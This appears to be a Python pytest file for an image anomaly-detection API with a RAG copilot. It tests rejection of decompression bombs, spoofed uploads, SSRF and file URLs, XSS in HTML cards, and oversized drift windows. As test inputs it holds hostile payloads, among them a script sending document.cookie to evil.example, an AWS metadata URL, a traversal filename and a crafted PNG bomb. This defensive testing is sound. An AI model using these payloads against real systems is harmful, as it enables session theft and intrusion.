from __future__ import annotations

import asyncio
import io
import json
import struct
import zlib

from fastapi import HTTPException, UploadFile
from PIL import Image
import pytest

from src import api, monitoring
from src.config import MAX_DRIFT_WINDOW_SIZE, PROJECT_ROOT, resolve_project_path
from src.eval_suite import bootstrap_ci, ejecutar_benchmark, generar_casos_100
from src.judge_eval import evaluar_consistencia_factual, validar_formato_exacto
from src.preprocessing import validate_image_bytes
from src.rag_copilot import (
    ManualRetriever,
    chunk_manual,
    generar_reporte_tecnico,
    openai_json_chat,
    validate_https_url,
)
from src.ui_formatting import (
    format_copilot_card_html,
    format_decision_card_html,
    format_stats_cards_html,
)


def _make_png_bytes(width: int = 64, height: int = 64) -> bytes:
    img = Image.new("RGB", (width, height), color=(120, 130, 140))
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()


def _make_png_header_bomb(width: int = 50_000, height: int = 50_000) -> bytes:
    """Craft a tiny PNG whose IHDR claims 50,000x50,000 pixels (2.5 GP decompression bomb)."""
    sig = b"\x89PNG\r\n\x1a\n"
    ihdr_data = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    ihdr_crc = struct.pack(">I", zlib.crc32(b"IHDR" + ihdr_data) & 0xFFFFFFFF)
    ihdr = struct.pack(">I", len(ihdr_data)) + b"IHDR" + ihdr_data + ihdr_crc
    idat_raw = zlib.compress(b"\x00" * 16)
    idat_crc = struct.pack(">I", zlib.crc32(b"IDAT" + idat_raw) & 0xFFFFFFFF)
    idat = struct.pack(">I", len(idat_raw)) + b"IDAT" + idat_raw + idat_crc
    iend_crc = struct.pack(">I", zlib.crc32(b"IEND") & 0xFFFFFFFF)
    iend = struct.pack(">I", 0) + b"IEND" + iend_crc
    return sig + ihdr + idat + iend


async def _asgi_get(app, path: str, query_string: str = "") -> tuple[int, dict[str, str], bytes]:
    messages: list[dict] = []

    async def receive():
        return {"type": "http.request", "body": b"", "more_body": False}

    async def send(message):
        messages.append(message)

    scope = {
        "type": "http",
        "asgi": {"version": "3.0"},
        "http_version": "1.1",
        "method": "GET",
        "scheme": "http",
        "path": path,
        "raw_path": path.encode("ascii"),
        "query_string": query_string.encode("ascii"),
        "headers": [(b"host", b"testserver")],
        "client": ("127.0.0.1", 50000),
        "server": ("testserver", 80),
    }
    await app(scope, receive, send)
    start = next(m for m in messages if m["type"] == "http.response.start")
    headers = {
        k.decode("latin1").lower(): v.decode("latin1")
        for k, v in start.get("headers", [])
    }
    body = b"".join(
        m.get("body", b"") for m in messages if m["type"] == "http.response.body"
    )
    return start["status"], headers, body


def test_security_decompression_bomb_rejected():
    bomb_bytes = _make_png_header_bomb(50_000, 50_000)
    with pytest.raises(ValueError, match=r"Dimensiones|pixeles|decompression-bomb|valida"):
        validate_image_bytes(bomb_bytes)


def test_security_oversized_dimensions_rejected():
    huge = _make_png_bytes(4200, 64)
    with pytest.raises(ValueError, match="Dimensiones excesivas"):
        validate_image_bytes(huge)


def test_security_format_spoofing_rejected():
    # GIF magic bytes masquerading with a .png filename
    gif = Image.new("RGB", (32, 32), color=(10, 20, 30))
    buf = io.BytesIO()
    gif.save(buf, format="GIF")
    upload = UploadFile(filename="../../etc/passwd.png", file=io.BytesIO(buf.getvalue()))
    with pytest.raises(HTTPException) as exc_info:
        api._read_and_validate_upload(upload)
    assert exc_info.value.status_code == 400


def test_security_disallowed_extension_rejected():
    upload = UploadFile(filename="payload.svg", file=io.BytesIO(b"<svg onload=alert(1)>"))
    with pytest.raises(HTTPException) as exc_info:
        api._read_and_validate_upload(upload)
    assert exc_info.value.status_code == 415


def test_security_ssrf_and_file_scheme_blocked(monkeypatch):
    for bad_url in (
        "file:///etc/passwd",
        "http://169.254.169.254/latest/meta-data/",
        "ftp://internal.host/data",
        "https://",
    ):
        with pytest.raises(ValueError, match="HTTPS"):
            validate_https_url(bad_url)

    monkeypatch.setenv("OPENAI_API_KEY", "sk-test-dummy")
    monkeypatch.setenv("OPENAI_API_URL", "file:///etc/passwd")
    with pytest.raises(ValueError, match="HTTPS"):
        openai_json_chat(system_prompt="sys", user_prompt="usr")


def test_security_streamlit_html_xss_escaped():
    xss_report = {
        "title": '<img src=x onerror="alert(1)">',
        "actions": [
            "<script>fetch('https://evil.example/?c='+document.cookie)</script>",
            " Revisar cierre ",
            'Aislar pieza "A&B"',
        ],
        "safety": "<svg/onload=alert('xss')>",
    }
    sections = [{"section": 'bottle - RECHAZADA"><script>alert(2)</script>'}]
    rendered = format_copilot_card_html(xss_report, sections)
    assert "<script>" not in rendered
    assert "<img " not in rendered
    assert "<svg" not in rendered
    assert "&lt;script&gt;" in rendered

    decision_html = format_decision_card_html(
        {
            "decision": "<script>evil()</script>",
            "anomaly_score": 4.2,
            "threshold": 4.0,
            "latency_ms": 18.5,
        },
        card_color='#fff;" onclick="alert(1)',
    )
    assert "<script>" not in decision_html
    assert '&quot; onclick=&quot;' in decision_html

    stats_html = format_stats_cards_html([("<b>Label</b>", "<script>1</script>")])
    assert "<script>" not in stats_html
    assert "&lt;b&gt;Label&lt;/b&gt;" in stats_html


def test_security_no_hardcoded_windows_user_paths_in_splits():
    splits_dir = PROJECT_ROOT / "data" / "splits"
    for split_file in splits_dir.glob("*_splits.json"):
        raw = split_file.read_text(encoding="utf-8")
        assert "C:\\Users\\" not in raw
        assert "OneDrive" not in raw
        doc = json.loads(raw)
        for key in ("train", "val_good", "test"):
            for entry in doc[key]:
                assert entry.startswith("data/raw/")
                resolved = resolve_project_path(entry)
                assert resolved.is_relative_to(PROJECT_ROOT)


def test_security_torch_load_uses_weights_only_true():
    for rel in ("src/evaluate.py", "src/pre_retrain_diagnosis.py"):
        source = (PROJECT_ROOT / rel).read_text(encoding="utf-8")
        assert "weights_only=False" not in source
        assert "weights_only=True" in source


def test_security_headers_and_drift_bounds_via_asgi(tmp_path, monkeypatch):
    monkeypatch.setattr(api, "LOG_PATH", tmp_path / "predictions.jsonl")
    monkeypatch.setattr(monitoring, "LOG_PATH", tmp_path / "predictions.jsonl")
    monkeypatch.setitem(api.loaded_models, "bottle", {"val_scores": [1.0 + 0.05 * i for i in range(25)]})

    status, headers, body = asyncio.run(_asgi_get(api.app, "/health"))
    assert status == 200
    assert headers["x-content-type-options"] == "nosniff"
    assert headers["x-frame-options"] == "DENY"
    assert headers["referrer-policy"] == "no-referrer"
    assert json.loads(body)["status"] == "ok"

    # Excessively large window_size must be rejected (DoS protection)
    status_dos, _, _ = asyncio.run(
        _asgi_get(
            api.app,
            "/monitoring/drift",
            f"category=bottle&window_size={MAX_DRIFT_WINDOW_SIZE + 1}",
        )
    )
    assert status_dos == 400

    # Valid drift request uses preloaded val_scores without disk unpickling
    status_ok, _, drift_body = asyncio.run(
        _asgi_get(api.app, "/monitoring/drift", "category=bottle&window_size=20")
    )
    assert status_ok == 200
    parsed = json.loads(drift_body)
    assert parsed["drift"]["drift_status"] == "INSUFICIENTES_DATOS"


def test_drift_detection_and_rag_benchmark_end_to_end(tmp_path, monkeypatch):
    log_file = tmp_path / "predictions.jsonl"
    monkeypatch.setattr(monitoring, "LOG_PATH", log_file)
    events = [
        {
            "timestamp": f"2026-12-30T12:00:{i:02d}Z",
            "category": "bottle",
            "score": 9.5 + (i * 0.01),
            "zona_decision": "RECHAZADA",
            "latency_ms": 15.0 + i,
        }
        for i in range(20)
    ]
    log_file.write_text("\n".join(json.dumps(e) for e in events) + "\n", encoding="utf-8")

    ref_scores = [2.0 + (i * 0.02) for i in range(40)]
    report = monitoring.build_drift_report("bottle", window_size=15, reference_scores=ref_scores)
    assert report["drift"]["drift_status"] == "ALERTA_DRIFT"
    assert report["operational"]["total_requests"] == 15
    assert report["ml"]["rejected_pct"] == 100.0

    # Hybrid retriever + RAG report + factual judge
    chunks = chunk_manual()
    retriever = ManualRetriever(chunks)
    multi = retriever.retrieve("bottle", "RECHAZADA", limit=2)
    assert len(multi) == 2
    assert multi[0]["section"] == "bottle - RECHAZADA"

    tech_report = generar_reporte_tecnico(
        {"category": "bottle", "decision": "RECHAZADA", "anomaly_score": 5.0, "threshold": 4.0},
        multi[:1],
    )
    assert validar_formato_exacto(tech_report) is True
    judge = evaluar_consistencia_factual(
        {"category": "bottle", "zona_decision": "RECHAZADA", "score": 5.0},
        tech_report,
    )
    assert judge["consistente"] is True

    # 100-case benchmark suite
    assert len(generar_casos_100()) == 100
    ci = bootstrap_ci([1.0, 1.0, 0.0, 1.0], iterations=50)
    assert 0.0 <= ci["ci95_low"] <= ci["mean"] <= ci["ci95_high"] <= 1.0

    monkeypatch.setattr("src.eval_suite.REPORT_PATH", tmp_path / "eval_100.json")
    bench = ejecutar_benchmark()
    assert bench["total_cases"] == 100
    assert bench["valid_slices_overall"]["context_precision"]["mean"] == 1.0
